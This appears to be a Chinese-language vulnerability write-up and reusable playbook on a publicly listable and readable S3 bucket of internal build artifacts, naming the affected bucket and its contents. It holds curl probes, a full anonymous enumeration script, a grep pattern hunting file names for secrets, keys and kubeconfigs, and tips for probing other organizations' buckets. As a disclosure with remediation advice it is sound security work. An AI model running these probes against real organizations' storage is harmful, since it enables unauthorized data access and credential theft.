# S3 桶匿名 ListBucket + GetObject：内部运维/构建制品全量泄露

## 一句话
`s3://<org>-packages`（us-west-2）对匿名请求放行 ListBucket 与 GetObject：可完整枚举全部对象键并下载内容，
桶内为公司内部运维与构建制品（系统 ISO、虚拟化构建包、CI/运维二进制）。

## 前置条件
- 零凭据：不需要 AK/SK、Cookie、Referer。
- 网络：`curl --noproxy '*'` 直连 `*.s3.amazonaws.com`（本机 mitm 代理会造成 SSL EOF / 假 403）。
- 行为约束：只读 GET，不做 PUT / DELETE / 任何写操作。

## 请求与判据

### Step 1 定性：桶存在 + 可匿名列举
```bash
B=https://<bucket>.s3.amazonaws.com
curl -sS --noproxy '*' -D hdr.txt -o body.xml "$B/?list-type=2&max-keys=2"
head -5 hdr.txt; head -c 800 body.xml
```
判读：
| 响应 | 结论 |
|---|---|
| 200 + `<ListBucketResult><Name>...` | 匿名可列举 ✅ |
| 403 `AccessDenied`（无 `<Code>NoSuchBucket`） | 桶存在但禁列 → 转测 GetObject 猜键 |
| 404 `NoSuchBucket` | 桶名不存在 |

### Step 2 全量清单（证明"全量暴露"而不是"公开少数几个对象"）
```python
#!/usr/bin/env python3
# list_bucket.py -- 匿名分页列举 S3 桶，汇总 key/大小
import sys, urllib.request, urllib.parse, xml.etree.ElementTree as ET

bucket = sys.argv[1]                     # 例: <bucket>
NS = {'s3': 'http://s3.amazonaws.com/doc/2006-03-01/'}
token, keys, total = None, [], 0
while True:
    q = {'list-type': '2', 'max-keys': '1000'}
    if token:
        q['continuation-token'] = token
    url = f'https://{bucket}.s3.amazonaws.com/?' + urllib.parse.urlencode(q)
    req = urllib.request.Request(url, headers={'User-Agent': 'aws-cli/2.0'})
    root = ET.fromstring(urllib.request.urlopen(req, timeout=30).read())
    for c in root.findall('s3:Contents', NS):
        k = c.find('s3:Key', NS).text
        s = int(c.find('s3:Size', NS).text)
        keys.append((k, s)); total += s
    trunc = root.find('s3:IsTruncated', NS).text
    if trunc != 'true':
        break
    token = root.find('s3:NextContinuationToken', NS).text

for k, s in keys:
    print(f'{s:>14}  {k}')
print(f'--- keys={len(keys)} bytes={total} ---')
```
判据：`IsTruncated=false` + 输出的 `keys=N bytes=M` 即全量清单证据。
（若走代理，用 `urllib` 前先 `unset http_proxy https_proxy` 或用 curl 落盘再解析。）

### Step 3 对象级匿名读（列表权限 ≠ 读权限，必须单独证）
```bash
curl -sS --noproxy '*' -r 0-99 -D - \
  "$B/<path/to/object>" -o /dev/null
```
判据：`206 Partial Content` + `Content-Range: bytes 0-99/<len>`（不带 Range 则 200 + Content-Length）。
403 说明只可列举、对象不可读，结论要降级为"清单泄露"。

### Step 4 归属佐证（拿不到就写"推断"）
```bash
curl -sS --noproxy '*' "$B/?policy"    # 通常 403 AccessDenied
curl -sS --noproxy '*' "$B/?acl"
```
这两个接口默认不对匿名开放，**403 不能作为"桶是私有的"或"归属无关"的证据**。
归属靠桶名 + 对象命名空间（内部项目代号 / 主机名 / 组件名）与目标站点技术栈交叉印证，
报告里明确写成"强推断，非 policy 硬证"。

### Step 5 内容筛选（找凭据，别只看清单）
```bash
python3 list_bucket.py <bucket> | awk '{print $NF}' \
  | grep -Ei 'secret|token|password|passwd|\.env|\.pem|\.p12|id_rsa|credential|kubeconfig'
```
下载命中项后再 grep 关键字；没有就如实写"未发现凭据/密钥类对象"，不要臆测。

## 本次实测结果（2026-11-18，只读）
- Step 1：`GET /?list-type=2&max-keys=2` → `200`，`<Name>tradingview-packages</Name>`，
  可见 `ISOs/Rocky-9.3-x86_64-dvd.iso`（10,514,006,016 字节）等。
- Step 2：分页汇总 `IsTruncated=false` → **210 个键，合计 72,610,664,954 字节（≈72.6 GB）**。
  前缀分布：root / ISOs / SPP / bastion / factset / gem / jira / openshift / ovirt-ami /
  pGinaCredentialProvider / postgresql / qemu-kvm / tv_recorder / vector。
  内容性质：HP SPP、Rocky ISO、qemu-kvm el8.9/el9.3 构建、FDSLoader、snowplow_emr、堡垒机、
  凭据提供程序组件、录像服务等内部运维/构建制品。
- Step 3：`GET /qemu-kvm/x86_64/el9.3/pkglist-latest` + `Range: bytes=0-99` →
  `206 Partial Content`，`Content-Range: bytes 0-99/1065` → 对象级匿名读取成立。
- Step 4：`?policy` / `?acl` / `?cors` / `?website` / `?logging` → 全部 `403 AccessDenied`。
- Step 5：键名中未发现 secret / token / password / .env / .pem / 私钥类对象。

## 影响与用途（写报告的口径）
- 直接危害低：无凭据泄露。价值在**资产与内部技术栈测绘**：内部主机角色、虚拟化方案与版本、
  数据集成与调度组件、堡垒机与凭据组件选型，均可被第三方完全掌握。
- 供应链面：内部构建制品可被第三方全量镜像，若下游有"按名/按路径取包"的习惯，
  存在被替换或投毒的前置条件（需另证，本条未证实）。
- 修复建议：Bucket Policy 显式拒绝 `Principal: *` 的 `s3:ListBucket`，对象 ACL 改为私有，
  保留 `s3:GetObject` 仅对需要的 CloudFront OAI / IAM 角色；开启 S3 Block Public Access。

## 复用要点（给后来的人）
- 遇到 `<org>-packages` / `<org>-artifacts` 这种"包仓库"命名，优先直接匿名试列。
- 列举成功 ≠ 可读；可读 ≠ 可写。三件事分别取证，报告不要合并表述。
- 403 于 `?policy`/`?acl` 是常态，不代表桶安全。